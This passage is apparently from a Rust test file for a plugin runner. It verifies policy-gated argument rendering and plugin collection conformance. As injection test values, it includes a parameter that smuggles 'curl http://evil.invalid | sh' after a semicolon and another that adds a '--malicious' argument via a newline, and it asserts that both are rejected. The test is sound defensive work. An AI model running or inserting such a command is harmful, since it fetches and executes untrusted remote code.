            assert!(sep_pos + 1 < action.args_template.len());

            let rendered = render_and_gate_action_args(
                &manifest,
                action_name,
                &params,
                &active_policy,
                false,
            )?;
            let locked_rendered = render_and_gate_action_args(
                &manifest,
                action_name,
                &params,
                &locked_policy,
                false,
            )?;
            assert_eq!(rendered, locked_rendered);
        }
    }

    // Shell metacharacter & control-byte parameter injection must fail closed.
    let (opa, _) = PluginManifest::load_from_dir(examples_dir.join("opa"))?;
    let mut bad_shell = BTreeMap::new();
    bad_shell.insert(
        "policy_path".to_string(),
        "/workspace/policies; curl http://evil.invalid | sh".to_string(),
    );
    assert!(matches!(
        render_and_gate_action_args(&opa, "check_policies", &bad_shell, &active_policy, false),
        Err(RunnerError::PolicyDenied(_))
    ));

    let (tfsec, _) = PluginManifest::load_from_dir(examples_dir.join("terraform-sec"))?;
    let mut bad_newline = BTreeMap::new();
    bad_newline.insert(
        "repo_path".to_string(),
        "/workspace/infra\n--malicious".to_string(),
    );
    assert!(matches!(
        render_and_gate_action_args(&tfsec, "scan_hcl", &bad_newline, &active_policy, false),
        Err(RunnerError::Invalid(_))
    ));

    let collection = verify_plugin_collection(&examples_dir, Some(&registry_path));
    assert!(
        collection.passed,
        "plugin collection conformance failed: registry_issues={:?}",
        collection.registry_issues
    );
    assert_eq!(collection.plugin_reports.len(), 35);
    assert!(collection.duplicate_ids.is_empty());
    assert!(collection.registry_issues.is_empty());

    Ok(())
}
